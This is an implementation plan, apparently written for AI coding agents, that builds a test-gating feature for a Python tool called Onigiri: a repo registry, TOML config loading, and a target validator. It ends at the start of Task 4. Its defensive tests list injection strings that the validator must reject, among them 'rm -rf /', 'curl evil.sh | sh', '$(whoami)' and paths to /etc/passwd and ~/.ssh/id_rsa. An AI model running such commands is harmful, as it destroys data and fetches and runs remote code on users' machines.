# Onigiri Test Gate Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Make "done" mean "the test is green" — register managed repos, read each repo's git-tracked `.onigiri.toml` for its test command, run one test safely against an agent-writable target, and refuse to mark a task done until that test passes.

**Architecture:** The command comes from a git-tracked file that no agent can write; the target comes from the database, which an agent can write. Those two are joined by `shlex.split`-ing the template and substituting the `{target}` **element** — never re-splitting the target — then `subprocess.run(argv, shell=False)`. Targets are validated at write time (no shell metacharacters, no `..`, must resolve inside the repo). The Done gate is enforced in exactly one place, `items.update_item`, so the CLI, the future UI, and any agent all hit the same wall.

**Tech Stack:** Python 3.12+, stdlib only — `tomllib`, `subprocess`, `shlex`, `xml.etree.ElementTree`, `pathlib`, `sqlite3`, `argparse`. **Zero new runtime dependencies.** `gh` is an external binary invoked as a subprocess, not a Python dependency. `pytest` for tests, `uv` for packaging.

**Spec:** `docs/spec.md` §§5, 13.

**Prerequisite:** Plan 1 (`docs/plans/2026-08-03-onigiri-core.md`) must be complete through Task 11. This plan modifies `src/onigiri/items.py` and `src/onigiri/models.py`, and adds subcommands to `src/onigiri/cli.py`.

## Global Constraints

- **Repo root:** `/Users/tannerkunz/coding/onigiri`. All paths below are relative to it.
- **Runtime dependencies: zero.** Nothing is added to `[project.dependencies]`. `tomllib`, `subprocess`, `shlex`, `xml.etree.ElementTree`, `pathlib` are stdlib.
- **`gh` is an external binary**, invoked with `shell=False` and an argv list. Its absence is a handled error, never a traceback.
- **Python:** `requires-python = ">=3.12"`. `tomllib` is stdlib from 3.11.
- **New modules:** `src/onigiri/repos.py`, `src/onigiri/runner.py`, `src/onigiri/ci.py`. 200–400 lines each, 800 hard maximum.
- **Import direction is one-way:** `runner` imports **stdlib only**. `repos` imports `models` and `keys`. `items` imports `runner` (never the reverse). `ci` imports `repos`, `items`, `runner`, `models`. No module imports `cli`.
- **Never `shell=True`.** Not in `runner.py`, not in `ci.py`, not in a test.
- **Never `subprocess.run(a_string)`.** Always an argv list.
- **Config file name:** `.onigiri.toml` at the repo root. Not `[tool.onigiri]` in `pyproject.toml`.
- **Test status:** `none`, `red`, `green` — already `CHECK`-constrained in `schema.sql`.
- **Item status:** `backlog`, `working`, `waiting`, `done`, `dropped`.
- **Default timeout:** 300 seconds, overridable per repo via `[limits] timeout`.
- **Type hints on every function signature and dataclass attribute.**
- **Dataclasses are `frozen=True, slots=True`.** Update functions return a new object; nothing is mutated in place.
- **Every error message names the file and the repo it came from.** A missing `[commands].test` makes `oni test` refuse, never guess.
- **Coverage:** 80% minimum. `runner.py` must be at 100% branch coverage on the validation path.
- **Commits:** conventional commits (`feat:`, `fix:`, `test:`, `chore:`, `docs:`). No attribution trailer.

---

### Task 1: The repo registry

**Files:**
- Modify: `src/onigiri/models.py` — add a `Repo` dataclass
- Create: `src/onigiri/repos.py`
- Modify: `src/onigiri/items.py` — `UPDATABLE` and `update_item` gain `repo_id`
- Modify: `src/onigiri/cli.py` — add the `repo` subcommand
- Test: `tests/test_repos.py`

**Interfaces:**
- Consumes: `db.connect`, `db.init_schema`, `keys.now`, `events.record`, `items.update_item`, `cli.main` — all from Plan 1.
- Produces:
  - `models.Repo(id: int, identity: str, path: str, added_at: str)` — frozen, with `from_row`.
  - `repos.identity_of(path: Path) -> str`
  - `repos.add_repo(conn: sqlite3.Connection, path: Path | str, *, at: str | None = None) -> Repo`
  - `repos.list_repos(conn: sqlite3.Connection) -> list[Repo]`
  - `repos.get_repo(conn: sqlite3.Connection, ident: str) -> Repo | None`
  - `repos.require_repo(conn: sqlite3.Connection, ident: str) -> Repo`
  - `items.update_item(..., repo_id: int | None = None)` — attaches an item to a repo.

- [ ] **Step 1: Write the failing tests**

`tests/test_repos.py`:
```python
import subprocess
from pathlib import Path

import pytest

from onigiri import items, repos


def _git(path: Path, *args: str) -> None:
    subprocess.run(["git", "-C", str(path), *args], check=True, capture_output=True)


@pytest.fixture
def git_repo(tmp_path: Path) -> Path:
    """A directory that is a git repo with an origin remote."""
    p = tmp_path / "auth"
    p.mkdir()
    _git(p, "init", "-q")
    _git(p, "remote", "add", "origin", "https://github.com/example/auth.git")
    return p


@pytest.fixture
def plain_dir(tmp_path: Path) -> Path:
    """A directory that is not a git repo. tmp_path has no git repo above it."""
    p = tmp_path / "plain"
    p.mkdir()
    return p


def test_identity_is_the_origin_remote(git_repo: Path) -> None:
    assert repos.identity_of(git_repo) == "https://github.com/example/auth.git"


def test_identity_falls_back_to_the_absolute_path(plain_dir: Path) -> None:
    assert repos.identity_of(plain_dir) == str(plain_dir.resolve())


def test_add_repo_stores_identity_and_absolute_path(conn, git_repo: Path) -> None:
    repo = repos.add_repo(conn, git_repo)
    assert repo.identity == "https://github.com/example/auth.git"
    assert repo.path == str(git_repo.resolve())
    assert repo.added_at


def test_add_repo_is_idempotent_on_identity(conn, git_repo: Path) -> None:
    first = repos.add_repo(conn, git_repo)
    second = repos.add_repo(conn, git_repo)
    assert first.id == second.id
    assert len(repos.list_repos(conn)) == 1


def test_add_repo_refreshes_the_path_when_a_repo_moves(
    conn, git_repo: Path, tmp_path: Path
) -> None:
    original = repos.add_repo(conn, git_repo)
    moved = tmp_path / "auth-moved"
    git_repo.rename(moved)
    again = repos.add_repo(conn, moved)
    assert again.id == original.id
    assert again.path == str(moved.resolve())


def test_add_repo_rejects_a_path_that_is_not_a_directory(conn, tmp_path: Path) -> None:
    missing = tmp_path / "nope"
    with pytest.raises(ValueError, match="not a directory"):
        repos.add_repo(conn, missing)


def test_list_repos_is_ordered_by_path(conn, tmp_path: Path) -> None:
    for name in ("zeta", "alpha"):
        d = tmp_path / name
        d.mkdir()
        repos.add_repo(conn, d)
    found = repos.list_repos(conn)
    assert [Path(r.path).name for r in found] == ["alpha", "zeta"]


def test_get_repo_by_identity_path_or_basename(conn, git_repo: Path) -> None:
    added = repos.add_repo(conn, git_repo)
    assert repos.get_repo(conn, added.identity).id == added.id
    assert repos.get_repo(conn, str(git_repo.resolve())).id == added.id
    assert repos.get_repo(conn, "auth").id == added.id


def test_get_repo_returns_none_for_an_unknown_ident(conn) -> None:
    assert repos.get_repo(conn, "nothing-like-this") is None


def test_require_repo_raises_with_the_ident_in_the_message(conn) -> None:
    with pytest.raises(KeyError, match="nothing-like-this"):
        repos.require_repo(conn, "nothing-like-this")


def test_get_repo_resolves_an_item_key_to_its_repo(conn, git_repo: Path) -> None:
    added = repos.add_repo(conn, git_repo)
    items.create_item(conn, kind="project", title="Auth", project_slug="AUTH")
    items.update_item(conn, "AUTH", repo_id=added.id)
    assert repos.get_repo(conn, "AUTH").id == added.id


def test_update_item_records_a_repo_id_event(conn, git_repo: Path) -> None:
    added = repos.add_repo(conn, git_repo)
    items.create_item(conn, kind="project", title="Auth", project_slug="AUTH")
    it = items.update_item(conn, "AUTH", repo_id=added.id, actor="human")
    assert it.repo_id == added.id
    row = conn.execute(
        "SELECT field, new FROM event WHERE item_key = 'AUTH' AND field = 'repo_id'"
    ).fetchone()
    assert row["new"] == str(added.id)
```

- [ ] **Step 2: Run the tests to verify they fail**

Run: `uv run pytest tests/test_repos.py -v`
Expected: `ModuleNotFoundError: No module named 'onigiri.repos'`.

- [ ] **Step 3: Add the `Repo` dataclass to `src/onigiri/models.py`**

Insert immediately after the module docstring's imports and before `class Item`, so `Repo` reads first — items reference repos, not the reverse:

```python
@dataclass(frozen=True, slots=True)
class Repo:
    id: int
    identity: str
    path: str
    added_at: str

    @classmethod
    def from_row(cls, row: sqlite3.Row) -> Self:
        return cls(**{k: row[k] for k in cls.__slots__})
```

- [ ] **Step 4: Write `src/onigiri/repos.py`**

```python
"""Managed repositories: identity, registration, and lookup.

A repo's identity is its ``origin`` remote URL when it has one, and its
absolute path otherwise. The remote is the better identity because it survives
the directory being moved or cloned to a second machine; the path is the honest
fallback for a repo that was never pushed anywhere.
"""

from __future__ import annotations

import sqlite3
import subprocess
from pathlib import Path

from onigiri import keys
from onigiri.models import Repo

GIT_TIMEOUT = 10  # seconds; `git remote get-url` is local and instant


def identity_of(path: Path) -> str:
    """Stable identity for the repo at ``path``.

    The ``origin`` remote URL when git can produce one, else the absolute path.
    A missing ``git`` binary, a directory that is not a repo, and a repo with no
    ``origin`` all fall back the same way — none of them is an error.
    """
    resolved = path.resolve()
    try:
        done = subprocess.run(
            ["git", "-C", str(resolved), "remote", "get-url", "origin"],
            shell=False,
            capture_output=True,
            text=True,
            timeout=GIT_TIMEOUT,
        )
    except (FileNotFoundError, subprocess.TimeoutExpired):
        return str(resolved)
    url = done.stdout.strip()
    return url if done.returncode == 0 and url else str(resolved)


def add_repo(
    conn: sqlite3.Connection, path: Path | str, *, at: str | None = None
) -> Repo:
    """Register a repo, or refresh the stored path of one already registered.

    Returns:
        The registered repo.

    Raises:
        ValueError: ``path`` is not an existing directory.
    """
    resolved = Path(path).expanduser().resolve()
    if not resolved.is_dir():
        raise ValueError(f"not a directory: {resolved}")

    identity = identity_of(resolved)
    row = conn.execute(
        "SELECT * FROM repo WHERE identity = ?", (identity,)
    ).fetchone()
    if row is not None:
        if row["path"] != str(resolved):
            conn.execute(
                "UPDATE repo SET path = ? WHERE id = ?", (str(resolved), row["id"])
            )
            conn.commit()
        return require_repo(conn, identity)

    conn.execute(
        "INSERT INTO repo (identity, path, added_at) VALUES (?,?,?)",
        (identity, str(resolved), at or keys.now()),
    )
    conn.commit()
    return require_repo(conn, identity)


def list_repos(conn: sqlite3.Connection) -> list[Repo]:
    """Every registered repo, ordered by path so the listing is stable."""
    rows = conn.execute("SELECT * FROM repo ORDER BY path").fetchall()
    return [Repo.from_row(r) for r in rows]


def get_repo(conn: sqlite3.Connection, ident: str) -> Repo | None:
    """Find a repo by identity, absolute path, directory name, or item key.

    Four lookups because four things get typed at this argument: the remote URL
    from `oni repo ls`, a path from a shell tab-complete, the bare directory
    name, and a project key like ``AUTH`` from the rest of the CLI.
    """
    row = conn.execute("SELECT * FROM repo WHERE identity = ?", (ident,)).fetchone()
    if row is None:
        expanded = str(Path(ident).expanduser())
        row = conn.execute(
            "SELECT * FROM repo WHERE path = ? OR path = ?",
            (ident, expanded),
        ).fetchone()
    if row is None:
        # Basename match. LIKE would need escaping; comparing the last segment
        # in SQL is not worth it, so filter in Python over a tiny table.
        matches = [r for r in list_repos(conn) if Path(r.path).name == ident]
        if len(matches) == 1:
            return matches[0]
        if len(matches) > 1:
            return None
    if row is None:
        # Raw SQL rather than importing items — repos must not depend on items.
        row = conn.execute(
            "SELECT r.* FROM repo r JOIN item i ON i.repo_id = r.id WHERE i.key = ?",
            (ident,),
        ).fetchone()
    return Repo.from_row(row) if row else None


def require_repo(conn: sqlite3.Connection, ident: str) -> Repo:
    """The repo matching ``ident``.

    Raises:
        KeyError: no repo matches. Register one with ``oni repo add PATH``.
    """
    repo = get_repo(conn, ident)
    if repo is None:
        raise KeyError(f"no repo matching {ident!r}; add one with `oni repo add PATH`")
    return repo
```

- [ ] **Step 5: Teach `items.update_item` about `repo_id`**

In `src/onigiri/items.py`, add `"repo_id"` to the `UPDATABLE` tuple:

```python
UPDATABLE: tuple[str, ...] = (
    "title", "body", "status", "type", "priority",
    "position", "test_target", "test_status", "due", "repo_id",
)
```

Add the keyword parameter to `update_item`'s signature, immediately after `test_status`:

```python
    test_status: str | None = None,
    repo_id: int | None = None,
    due: str | None = None,
```

And add it to the `proposed` dict inside `update_item`:

```python
    proposed = {
        "title": title, "body": body, "status": status, "type": type,
        "priority": priority, "position": position, "test_target": test_target,
        "test_status": test_status, "repo_id": repo_id, "due": due,
    }
```

No other change is needed: the existing diff-and-event machinery writes the
`repo_id` event for free.

- [ ] **Step 6: Run the tests to verify they pass**

Run: `uv run pytest tests/test_repos.py -v`
Expected: all 12 pass.

- [ ] **Step 7: Add the `repo` subcommand to `src/onigiri/cli.py`**

Add `repos` to the package import line:

```python
from onigiri import config, db, docs, items, links, query, repos, search
```

Add this helper next to `_line`:

```python
def _repo_line(r: Repo) -> str:
    return f"{r.id:<4} {r.identity:<50} {r.path}"
```

and extend the `models` import:

```python
from onigiri.models import Item, Repo
```

In `_build_parser`, register the subcommand just before `sub.add_parser("triage", ...)`:

```python
    repo = sub.add_parser("repo", help="managed repositories")
    repo_sub = repo.add_subparsers(dest="sub", required=True)
    ra = repo_sub.add_parser("add", help="register a repo")
    ra.add_argument("path")
    repo_sub.add_parser("ls", help="list registered repos")
```

In `_dispatch`, add a case before `case "triage":`:

```python
        case "repo":
            if args.sub == "add":
                r = repos.add_repo(conn, args.path)
                _emit(_d(r), j, _repo_line(r))
            else:
                found = repos.list_repos(conn)
                _emit(_d(found), j, "\n".join(_repo_line(r) for r in found))
```

- [ ] **Step 8: Write the CLI tests**

Append to `tests/test_cli.py`:

```python
def test_repo_add_and_ls(home, capsys, tmp_path) -> None:
    d = tmp_path / "proj"
    d.mkdir()
    assert run("repo", "add", str(d)) == 0
    capsys.readouterr()
    assert run("--json", "repo", "ls") == 0
    out = json.loads(capsys.readouterr().out)
    assert len(out) == 1 and out[0]["path"] == str(d.resolve())


def test_repo_add_missing_path_exits_2(home, capsys, tmp_path) -> None:
    assert run("repo", "add", str(tmp_path / "gone")) == 2
    assert "not a directory" in capsys.readouterr().err
```

- [ ] **Step 9: Run the full suite**

Run: `uv run pytest -v`
Expected: all pass, including the pre-existing Plan 1 tests.

- [ ] **Step 10: Commit**

```bash
cd /Users/tannerkunz/coding/onigiri
git add src/onigiri/repos.py src/onigiri/models.py src/onigiri/items.py \
        src/onigiri/cli.py tests/test_repos.py tests/test_cli.py
git commit -m "feat: register managed repos with git-remote identity"
```

---

### Task 2: Reading `.onigiri.toml`

The command that gets executed comes from here and nowhere else. This file is
git-tracked and code-reviewed; the database is not. Everything in this task
exists to make that boundary explicit and to make its failures loud.

**Files:**
- Modify: `src/onigiri/repos.py` — add `RepoConfig`, `ConfigError`, `load_config`, `require_command`
- Test: `tests/test_repo_config.py`

**Interfaces:**
- Consumes: `repos.Repo` and `repos.add_repo` from Task 1.
- Produces:
  - `repos.CONFIG_NAME: str = ".onigiri.toml"`
  - `repos.DEFAULT_TIMEOUT: int = 300`
  - `repos.ConfigError(Exception)`
  - `repos.RepoConfig(key: str | None, test: str | None, collect: str | None, lint: str | None, timeout: int)` — frozen.
  - `repos.load_config(repo: Repo) -> RepoConfig`
  - `repos.require_command(repo: Repo, cfg: RepoConfig, name: str) -> str`

- [ ] **Step 1: Write the failing tests**

`tests/test_repo_config.py`:
```python
from pathlib import Path

import pytest

from onigiri import repos

GOOD = """\
[project]
key = "AUTH"

[commands]
test    = "uv run pytest {target}"
collect = "uv run pytest --collect-only -q {target}"
lint    = "uv run ruff check"

[limits]
timeout = 120
"""


@pytest.fixture
def repo(conn, tmp_path: Path):
    d = tmp_path / "auth"
    d.mkdir()
    return repos.add_repo(conn, d)


def _write(repo, text: str) -> None:
    Path(repo.path, repos.CONFIG_NAME).write_text(text, encoding="utf-8")


def test_load_config_reads_every_field(repo) -> None:
    _write(repo, GOOD)
    cfg = repos.load_config(repo)
    assert cfg.key == "AUTH"
    assert cfg.test == "uv run pytest {target}"
    assert cfg.collect == "uv run pytest --collect-only -q {target}"
    assert cfg.lint == "uv run ruff check"
    assert cfg.timeout == 120


def test_timeout_defaults_to_300(repo) -> None:
    _write(repo, '[commands]\ntest = "pytest {target}"\n')
    assert repos.load_config(repo).timeout == repos.DEFAULT_TIMEOUT


def test_absent_commands_are_none_not_an_error(repo) -> None:
    _write(repo, '[project]\nkey = "AUTH"\n')
    cfg = repos.load_config(repo)
    assert cfg.test is None and cfg.collect is None and cfg.lint is None


def test_missing_file_names_the_file_and_the_repo(repo) -> None:
    with pytest.raises(repos.ConfigError) as exc:
        repos.load_config(repo)
    message = str(exc.value)
    assert repos.CONFIG_NAME in message
    assert repo.identity in message


def test_malformed_toml_names_the_file_and_the_repo(repo) -> None:
    _write(repo, "[commands\ntest = nope")
    with pytest.raises(repos.ConfigError) as exc:
        repos.load_config(repo)
    message = str(exc.value)
    assert repos.CONFIG_NAME in message
    assert repo.identity in message


def test_commands_must_be_a_table(repo) -> None:
    _write(repo, 'commands = "pytest"\n')
    with pytest.raises(repos.ConfigError, match=r"\[commands\] must be a table"):
        repos.load_config(repo)


def test_a_command_must_be_a_string(repo) -> None:
    _write(repo, "[commands]\ntest = 42\n")
    with pytest.raises(repos.ConfigError, match="commands.test must be a string"):
        repos.load_config(repo)


def test_timeout_must_be_a_positive_int(repo) -> None:
    _write(repo, "[limits]\ntimeout = 0\n")
    with pytest.raises(repos.ConfigError, match="limits.timeout"):
        repos.load_config(repo)


def test_timeout_rejects_a_bool_disguised_as_an_int(repo) -> None:
    # bool is a subclass of int in Python; `timeout = true` must not become 1.
    _write(repo, "[limits]\ntimeout = true\n")
    with pytest.raises(repos.ConfigError, match="limits.timeout"):
        repos.load_config(repo)


def test_require_command_returns_the_template(repo) -> None:
    _write(repo, GOOD)
    cfg = repos.load_config(repo)
    assert repos.require_command(repo, cfg, "test") == "uv run pytest {target}"


def test_require_command_refuses_rather_than_guessing(repo) -> None:
    _write(repo, '[project]\nkey = "AUTH"\n')
    cfg = repos.load_config(repo)
    with pytest.raises(repos.ConfigError) as exc:
        repos.require_command(repo, cfg, "test")
    message = str(exc.value)
    assert "[commands].test" in message
    assert repos.CONFIG_NAME in message
    assert repo.identity in message
    # It must not have invented pytest, npm test, or anything else.
    assert "pytest" not in message
```

- [ ] **Step 2: Run the tests to verify they fail**

Run: `uv run pytest tests/test_repo_config.py -v`
Expected: `AttributeError: module 'onigiri.repos' has no attribute 'CONFIG_NAME'`.

- [ ] **Step 3: Add the config layer to `src/onigiri/repos.py`**

Extend the imports at the top of the file:

```python
import sqlite3
import subprocess
import tomllib
from dataclasses import dataclass
from pathlib import Path
```

Add these constants beside `GIT_TIMEOUT`:

```python
CONFIG_NAME = ".onigiri.toml"
DEFAULT_TIMEOUT = 300  # seconds
COMMANDS: tuple[str, ...] = ("test", "collect", "lint")
```

Append to the end of the module:

```python
class ConfigError(Exception):
    """A repo's ``.onigiri.toml`` is missing, malformed, or incomplete."""


@dataclass(frozen=True, slots=True)
class RepoConfig:
    """The git-tracked half of the trust boundary.

    Every field here came from a file in the repo, not from the database. No
    agent, voice memo, or CLI flag can change what ends up in ``test``.
    """

    key: str | None
    test: str | None
    collect: str | None
    lint: str | None
    timeout: int


def config_path(repo: Repo) -> Path:
    """Where this repo's config lives."""
    return Path(repo.path) / CONFIG_NAME


def load_config(repo: Repo) -> RepoConfig:
    """Parse ``.onigiri.toml`` at the repo root.

    Raises:
        ConfigError: the file is absent, unreadable, not valid TOML, or has a
            field of the wrong type. Every message names both the file and the
            repo, because the caller is usually looking at neither.
    """
    path = config_path(repo)
    try:
        raw = path.read_bytes()
    except FileNotFoundError:
        raise ConfigError(
            f"{path} not found — repo {repo.identity} has no {CONFIG_NAME}"
        ) from None
    except OSError as exc:
        raise ConfigError(f"{path} unreadable ({exc}) — repo {repo.identity}") from exc

    try:
        data = tomllib.loads(raw.decode("utf-8"))
    except (tomllib.TOMLDecodeError, UnicodeDecodeError) as exc:
        raise ConfigError(f"{path} is not valid TOML ({exc}) — repo {repo.identity}") from exc

    project = data.get("project", {})
    commands = data.get("commands", {})
    limits = data.get("limits", {})
    for name, table in (("project", project), ("commands", commands), ("limits", limits)):
        if not isinstance(table, dict):
            raise ConfigError(f"{path}: [{name}] must be a table — repo {repo.identity}")

    resolved: dict[str, str | None] = {}
    for name in COMMANDS:
        value = commands.get(name)
        if value is not None and not isinstance(value, str):
            raise ConfigError(
                f"{path}: commands.{name} must be a string — repo {repo.identity}"
            )
        resolved[name] = value

    timeout = limits.get("timeout", DEFAULT_TIMEOUT)
    # bool is a subclass of int; `timeout = true` would otherwise become 1 second.
    if isinstance(timeout, bool) or not isinstance(timeout, int) or timeout <= 0:
        raise ConfigError(
            f"{path}: limits.timeout must be a positive integer, got {timeout!r}"
            f" — repo {repo.identity}"
        )

    key = project.get("key")
    if key is not None and not isinstance(key, str):
        raise ConfigError(f"{path}: project.key must be a string — repo {repo.identity}")

    return RepoConfig(
        key=key,
        test=resolved["test"],
        collect=resolved["collect"],
        lint=resolved["lint"],
        timeout=timeout,
    )


def require_command(repo: Repo, cfg: RepoConfig, name: str) -> str:
    """The named command template.

    Raises:
        ConfigError: the repo does not configure it. Onigiri refuses rather than
            guessing a default — a guessed test command is a command nobody
            reviewed, which is the whole thing this design exists to prevent.
    """
    if name not in COMMANDS:
        raise ValueError(f"unknown command {name!r}; expected one of {COMMANDS}")
    template = getattr(cfg, name)
    if not template:
        raise ConfigError(
            f"repo {repo.identity} has no [commands].{name} in {config_path(repo)};"
            f" add one — Onigiri will not guess a command"
        )
    return template
```

- [ ] **Step 4: Run the tests to verify they pass**

Run: `uv run pytest tests/test_repo_config.py -v`
Expected: all 11 pass.

- [ ] **Step 5: Commit**

```bash
cd /Users/tannerkunz/coding/onigiri
git add src/onigiri/repos.py tests/test_repo_config.py
git commit -m "feat: read per-repo commands from .onigiri.toml"
```

---

### Task 3: Target validation — the write-time half of the trust boundary

`item.test_target` is agent-writable: a voice memo an LLM parsed can land here.
This task decides what may ever be stored in that column. It is a pure
function with no I/O beyond `Path.resolve`, so it is cheap to call from every
write path and trivial to test exhaustively.

**Files:**
- Create: `src/onigiri/runner.py`
- Test: `tests/test_runner_targets.py`

**Interfaces:**
- Consumes: nothing — `runner` imports only stdlib and `onigiri.models`, so `items` can import it without a cycle.
- Produces:
  - `runner.TargetError(ValueError)`
  - `runner.MAX_TARGET_LEN: int = 512`
  - `runner.validate_target(target: str, repo_path: Path | str | None = None) -> str` — returns the target unchanged, or raises.

- [ ] **Step 1: Write the failing tests**

`tests/test_runner_targets.py`:
```python
from pathlib import Path

import pytest

from onigiri import runner


@pytest.fixture
def repo_path(tmp_path: Path) -> Path:
    d = tmp_path / "auth"
    (d / "tests").mkdir(parents=True)
    (d / "tests" / "test_auth.py").write_text("def test_login(): pass\n")
    return d


# --- what must be accepted -------------------------------------------------

@pytest.mark.parametrize(
    "target",
    [
        "tests/test_auth.py::test_login",
        "tests/test_auth.py",
        "tests/test_auth.py::TestLogin::test_ok",
        "tests/test_auth.py::test_login[case-1]",  # pytest parametrize id
        "src/auth.test.ts",
        "renders the login form",  # jest -t, a bare name with spaces
        "test_login",
    ],
)
def test_legitimate_targets_are_accepted(target: str, repo_path: Path) -> None:
    assert runner.validate_target(target, repo_path) == target


# --- the security cases ----------------------------------------------------

def test_command_chaining_is_rejected_at_write_time(repo_path: Path) -> None:
    with pytest.raises(runner.TargetError, match="shell metacharacter"):
        runner.validate_target("foo.py::test_x; rm -rf /", repo_path)


@pytest.mark.parametrize(
    "target",
    [
        "foo.py::test_x; rm -rf /",
        "foo.py::test_x && curl evil.sh | sh",
        "foo.py::$(whoami)",
        "foo.py::`whoami`",
        "foo.py::test_x | tee /tmp/x",
        "foo.py::test_x > /etc/passwd",
        "foo.py::test_x\nrm -rf /",
        "foo.py::test_x\n",  # a bare trailing newline: `^...$` would accept this
        "foo.py::test_'x",
        'foo.py::test_"x',
        "foo.py::test_x\;id",
        "*",
        "~/.ssh/id_rsa",
        "foo.py::test_x #comment",
    ],
)
def test_every_shell_metacharacter_is_rejected(target: str, repo_path: Path) -> None:
    with pytest.raises(runner.TargetError):
        runner.validate_target(target, repo_path)


@pytest.mark.parametrize(
    "target",
    [
        "../../../etc/passwd",
        "..",
        "tests/../../outside/test_x.py",
        "tests/../../../etc/passwd::test_login",
    ],
)
def test_dot_dot_escapes_are_rejected(target: str, repo_path: Path) -> None:
    with pytest.raises(runner.TargetError, match=r"\.\."):
        runner.validate_target(target, repo_path)


def test_an_absolute_path_outside_the_repo_is_rejected(repo_path: Path) -> None:
    with pytest.raises(runner.TargetError, match="outside the repo"):
        runner.validate_target("/etc/passwd::test_login", repo_path)


def test_a_symlink_pointing_out_of_the_repo_is_rejected(repo_path: Path, tmp_path: Path) -> None:
    outside = tmp_path / "outside"
    outside.mkdir()
    (repo_path / "escape").symlink_to(outside)
    with pytest.raises(runner.TargetError, match="outside the repo"):
        runner.validate_target("escape/test_x.py::test_y", repo_path)


def test_a_file_that_does_not_exist_is_still_syntactically_valid(repo_path: Path) -> None:
    # Existence is the `collect` dry-run's job (Task 5), not this function's.
    assert runner.validate_target("tests/test_ghost.py::test_x", repo_path)


def test_an_empty_or_blank_target_is_rejected(repo_path: Path) -> None:
    for target in ("", "   ", "::test_login"):
        with pytest.raises(runner.TargetError):
            runner.validate_target(target, repo_path)


def test_an_absurdly_long_target_is_rejected(repo_path: Path) -> None:
    with pytest.raises(runner.TargetError, match="too long"):
        runner.validate_target("a" * (runner.MAX_TARGET_LEN + 1), repo_path)


def test_a_null_byte_is_rejected(repo_path: Path) -> None:
    with pytest.raises(runner.TargetError):
        runner.validate_target("tests/test_auth.py\x00::test_login", repo_path)


def test_syntax_is_checked_even_without_a_repo_path() -> None:
    # An item with no repo attached still cannot store a chained command.
    with pytest.raises(runner.TargetError, match="shell metacharacter"):
        runner.validate_target("foo.py::test_x; rm -rf /", None)
    assert runner.validate_target("tests/test_auth.py::test_login", None)
```

- [ ] **Step 2: Run the tests to verify they fail**

Run: `uv run pytest tests/test_runner_targets.py -v`
Expected: `ModuleNotFoundError: No module named 'onigiri.runner'`.

- [ ] **Step 3: Write `src/onigiri/runner.py`**

```python
"""Running one test, safely.

The trust boundary of this whole product lives in this file.

    The command comes from `.onigiri.toml`, which is git-tracked and reviewed.
    The target comes from `item.test_target`, which an LLM can write.

The two meet exactly once, in :func:`build_argv`, which substitutes the target
as a single already-split argv element. The target is never concatenated into a
a string, never re-split, and never sees a shell. A target containing `;` is
rejected at write time by :func:`validate_target`; if one reaches the runner
anyway it is one inert argument that the test binary will merely fail to find.

This module imports only stdlib and :mod:`onigiri.models`, so :mod:`onigiri.items`
can import it for write-time validation without an import cycle.
"""

from __future__ import annotations

import re
import shlex
from pathlib import Path

MAX_TARGET_LEN = 512

# An allowlist, not a denylist. A denylist is a list of the attacks someone
# thought of; this is a list of what a test node id actually needs.
#   letters digits _ . / : -   pytest and vitest node ids
#   [ ]                        pytest parametrize ids: test_x[case-1]
#   space                      jest -t "renders the login form"
# Everything else — ; & | $ ` ( ) < > " ' \ * ? ~ # ! { } newline, NUL — is out.
#
# \A and \Z, never ^ and $: `$` also matches immediately before a trailing
# newline, so `^...$` would accept "test_x\n" — a target with a newline in it.
_TARGET_RE = re.compile(r"\A[A-Za-z0-9_./:\-\[\] ]+\Z")


class TargetError(ValueError):
    """A test target is unsafe or malformed. Never store one of these."""


def validate_target(target: str, repo_path: Path | str | None = None) -> str:
    """Check a test target before it is persisted or executed.

    Three independent checks, all of which must pass:

    1. **Character allowlist.** No shell metacharacter can survive, so even a
       future caller that gets `shell=False` wrong cannot be made to chain.
    2. **No ``..`` path segment.** Checked per segment, so ``a..b`` — a legal
       filename — is allowed while ``a/../b`` is not.
    3. **Containment.** With ``repo_path`` given, the file portion (everything
       before the first ``::``) must resolve inside the repo. ``resolve()``
       follows symlinks, so a symlink pointing out is caught too.

    Args:
        target: The candidate target, e.g. ``tests/test_auth.py::test_login``.
        repo_path: The repo root. When None only checks 1 and 2 run — used for
            items that have no repo attached yet.

    Returns:
        ``target`` unchanged, so callers can write ``x = validate_target(x)``.

    Raises:
        TargetError: any check fails. The message says which one and why.
    """
    if not isinstance(target, str):
        raise TargetError(f"test target must be a string, got {type(target).__name__}")
    if not target.strip():
        raise TargetError("test target is empty")
    if len(target) > MAX_TARGET_LEN:
        raise TargetError(
            f"test target is too long ({len(target)} > {MAX_TARGET_LEN} characters)"
        )
    if not _TARGET_RE.match(target):
        bad = sorted({c for c in target if not _TARGET_RE.match(c)})
        shown = ", ".join(repr(c) for c in bad)
        raise TargetError(
            f"test target {target!r} contains a shell metacharacter or control"
            f" character ({shown}); node ids may use letters, digits, and _./:-[] only"
        )

    file_part = target.split("::", 1)[0].strip()
    if not file_part:
        raise TargetError(f"test target {target!r} has no file portion before '::'")
    if ".." in file_part.split("/"):
        raise TargetError(f"test target {target!r} contains a '..' path segment")

    if repo_path is None:
        return target

    root = Path(repo_path).resolve()
    resolved = (root / file_part).resolve()
    # `root / "/etc/passwd"` is `/etc/passwd` — pathlib discards the left side
    # for an absolute right side, so this one check covers absolute paths too.
    if not resolved.is_relative_to(root):
        raise TargetError(
            f"test target {target!r} resolves to {resolved}, outside the repo at {root}"
        )
    return target
```

- [ ] **Step 4: Run the tests to verify they pass**

Run: `uv run pytest tests/test_runner_targets.py -v`
Expected: all pass — 7 accepted targets, 14 metacharacter rejections, 4 `..` rejections, plus the rest.

- [ ] **Step 5: Prove the allowlist by hand**

Run:
```bash
cd /Users/tannerkunz/coding/onigiri
uv run python -c "
from onigiri.runner import validate_target, TargetError
for t in ['foo.py::test_x; rm -rf /', 'foo.py::\$(id)', '../../etc/passwd']:
    try:
        validate_target(t, '.')
        print('ACCEPTED (BUG):', t)
    except TargetError as e:
        print('rejected:', t, '->', e)
"
```
Expected: three `rejected:` lines, no `ACCEPTED (BUG)`.

- [ ] **Step 6: Commit**

```bash
cd /Users/tannerkunz/coding/onigiri
git add src/onigiri/runner.py tests/test_runner_targets.py
git commit -m "feat: validate test targets against an allowlist before storing them"
```

---

### Task 4: The runner — where the reviewed command meets the agent-written target

The single most security-sensitive function in Onigiri. Read the tests before
the implementation; they are the specification.

**Files:**
- Modify: `src/onigiri/runner.py` — add `CommandError`, `TestRun`, `build_argv`, `run_test`
- Test: `tests/test_runner_exec.py`

**Interfaces:**
- Consumes: `runner.validate_target` and `runner.TargetError` from Task 3.
- Produces:
